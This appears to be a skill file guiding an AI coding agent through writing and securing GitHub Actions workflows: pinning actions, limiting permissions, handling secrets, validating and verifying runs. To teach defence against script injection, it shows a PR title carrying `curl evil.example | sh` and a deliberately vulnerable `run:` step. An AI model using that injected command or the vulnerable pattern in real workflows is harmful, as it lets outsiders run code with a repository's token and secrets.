---
name: github-actions
description: Writes, changes and debugs GitHub Actions workflows (CI, scheduled jobs, deploys, tag-triggered releases). Starts from how the repo already builds and tests, writes the smallest useful workflow, hardens it (least-privilege permissions, locked or SHA-pinned actions, no script injection, safe secrets and fork PRs), validates it before pushing, then watches the run and fixes the real cause of any failure. Use when the user invokes /github-actions, asks to add or set up CI/CD, a pipeline, a workflow or automated checks, wants a failing or slow Actions run diagnosed, or whenever a task touches a file under .github/workflows, even if GitHub Actions is never named.
---

# GitHub Actions

A workflow runs on every contributor's push, holds the repository's token and
secrets, and blocks every merge when it is wrong. Read the repo first, start
small, harden, prove it runs, and ship it through a pull request.

## Look before writing

```bash
ls .github/workflows/ .github/actions/ .github/dependabot.yml 2>/dev/null
gh api 'repos/{owner}/{repo}' --jq .default_branch   # gh fills {owner}/{repo}
gh pr checks RECENT_PR_NUMBER --required             # what gates merging today
```

- **Follow the existing workflows**: naming, runner, pinning, caching. Add a
  job to an existing workflow before creating a file that repeats its setup.
- **Call the commands people run** (`package.json` scripts, Makefile, tox,
  CONTRIBUTING), after running them locally.
- **Take tool versions from the repo's files** (`.nvmrc`, `.python-version`,
  `go.mod`) through the setup action's `*-version-file` input. Quote a version
  written inline: unquoted `3.10` is the number 3.1.
- **Know what gates merging.** Required checks match on job name. A renamed
  job, or a required workflow skipped by a `paths:` or `branches:` filter,
  leaves every PR waiting forever. With a merge queue, required workflows also
  need the `merge_group` trigger.

## Start with the smallest useful workflow

One job with checks that already pass locally. A matrix, coverage, deploys and
bots come later, one PR each.

```yaml
name: CI

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@<40-char-commit-sha> # vX.Y.Z
        with:
          persist-credentials: false
      - uses: actions/setup-node@<40-char-commit-sha> # vX.Y.Z
        with:
          node-version-file: .nvmrc
          cache: npm
      - run: npm ci
      - run: npm run lint
      - run: npm test
```

- **Triggers**: a bare `on: push` runs twice for every PR branch.
  `workflow_dispatch` and `schedule` (cron, UTC) work only once the file is on
  the default branch.
- **`permissions`**: naming one permission sets all others to none. A job-level
  block replaces the top-level one, so repeat `contents: read` in it.
- **`persist-credentials: false`**: drop it only in a job that pushes.
- **`concurrency`**: cancel superseded PR runs. Never cancel a deploy or
  release halfway.
- **`timeout-minutes`**: the default is 360. Set two to three times the normal
  duration.
- **Runner**: `ubuntu-latest` moves to a new Ubuntu release when GitHub decides.
  Name a version (`ubuntu-24.04`) when the job depends on system packages.

## Lock what the workflow runs

A tag can be repointed to new code that runs with the workflow's token and
secrets. GitHub offers two protections:

**The repo has `.github/workflows/actions.lock`.** The lockfile records a commit
for every action, including the actions those actions use, which SHA pins do not
cover. Keep `uses:` on version tags, run `gh actions-lock` after every change to
a `uses:` line, and commit the result. Never edit the file by hand, and never
pass `--accept-moved` without the user's yes: it accepts rewritten history.

**No lockfile.** Pin every action from another repository to a full commit SHA,
`actions/*` included. Look versions up; those from memory are stale:

```bash
gh api repos/OWNER/REPO/releases/latest --jq .tag_name   # e.g. v1.2.3
git ls-remote https://github.com/OWNER/REPO 'refs/tags/v1.2.3' 'refs/tags/v1.2.3^{}'
```

If a second line ending in `^{}` is printed, that line holds the commit. Resolve
against the action's own repository, never a fork. Write `uses:
OWNER/REPO@<sha> # v1.2.3`; with the version on the same line, Dependabot updates
both. SHA pins get no Dependabot security alerts, so add a `package-ecosystem:
github-actions` entry to `.github/dependabot.yml` if it is missing.

GitHub recommends the lockfile over SHA pins. Propose it when a repo has many
third-party actions, but let the owner decide. Setup is `gh extension install
github/gh-actions-lock`, then `gh actions-lock`. An allowlist of tag-pinned
actions stops matching afterwards, because it is checked against the locked SHAs.

**Reusable workflows** (`jobs.<id>.uses`) from another repository are not covered
by the lockfile. Pin them to a full SHA in either case.

## Untrusted input and secrets

`${{ }}` is pasted into a `run:` script before the shell starts, so a PR titled
`"; curl evil.example | sh; "` becomes code. Anything an outsider can type is
untrusted: titles, bodies, comments, labels, branch names (`github.head_ref`),
commit messages, author names. Pass it as data:

```yaml
# vulnerable
- run: echo "Checking ${{ github.event.pull_request.title }}"

# safe
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Checking $TITLE"
```

- Put secrets in the `env:` of the one step that uses them. Never `echo` them or
  dump `env`: masking matches the exact value only, so a base64 copy prints in
  clear.
- Prefer OIDC (`id-token: write`) to a stored cloud key.
- Name the secrets the workflow expects in the PR. Only the owner can add them.
- Fork PRs under `pull_request` get a read-only token and no secrets. Skip the
  secret-dependent steps for them.
- `pull_request_target`, `workflow_run` and `issue_comment` run with secrets on
  events an outsider can cause. Read
  [references/privileged-triggers.md](references/privileged-triggers.md) before
  using any of them.

## Validate before pushing

Run `actionlint` from the repo root (`go install
github.com/rhysd/actionlint/cmd/actionlint@latest` or `brew install
actionlint`). With `shellcheck` installed it also checks the `run:` scripts.

Without it, at least prove that the file parses (`yq . FILE`) and say in the PR
that actionlint was not run. PyYAML loads the `on:` key as boolean `True`; that
is not a defect.

## Verify after pushing

The work is done when a run has passed, not when the file is committed.

```bash
git push -u origin BRANCH
gh run list --branch BRANCH --limit 5         # run id; appears after a few seconds
gh run watch RUN_ID --exit-status --compact   # blocks; non-zero on failure
gh run view RUN_ID --log-failed > /tmp/ci.log 2>&1
grep -n -i -m 20 'error\|fail' /tmp/ci.log
```

On failure, read the failing step's log, reproduce locally, fix the cause and
push again. Read [references/troubleshooting.md](references/troubleshooting.md)
when no run appears, the failure does not reproduce locally, the push is
rejected, or the run is slow.

Never reach green with `continue-on-error`, `|| true`, `if: false`, a deleted or
skipped test, loosened lint rules, or a filter that keeps the job from running.
If a check already fails on the default branch or is flaky (confirm with one
`gh run rerun RUN_ID --failed`), say so and let the user decide.

## Ship it through a draft PR

Write the description with `github-docs`. It must say what triggers the workflow
and what it now blocks; which permissions, secrets and actions it brings in;
what the owner has to set up by hand; how to run the same checks locally; and
link a passing run.

## Related skills

- `github-releases`: versioning, tagging and a tag-triggered release workflow.
- `github-docs`: the PR description and README.
- `github-lookup`: search for an existing action first.
- `lean-output`: send CI logs to a file and grep them.
